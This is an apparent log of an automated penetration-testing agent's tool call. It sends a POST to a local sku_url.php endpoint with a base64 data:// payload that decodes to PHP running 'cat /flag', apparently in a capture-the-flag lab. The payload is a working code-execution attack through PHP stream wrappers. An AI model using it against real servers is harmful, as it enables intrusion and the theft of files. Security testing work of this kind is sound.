# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, test if sku_url.php accepts data:// protocol to read local files or execute code","directly_call_identifier":"test_sku_url_ssrf_data_protocol","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"method":"POST","post-params":"url=data://text/plain;base64,PD9waHAgc3lzdGVtKCdjYXQgL2ZsYWcnKTs=","redirect-times":3,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:8081/sku_url.php"},"next_movements":[{"content":"尝试通过sku_url.php的url参数使用data://协议或php://input包装器读取本地文件或执行代码","id":"test_sku_url_ssrf_data_protocol","op":"doing"}]}
```

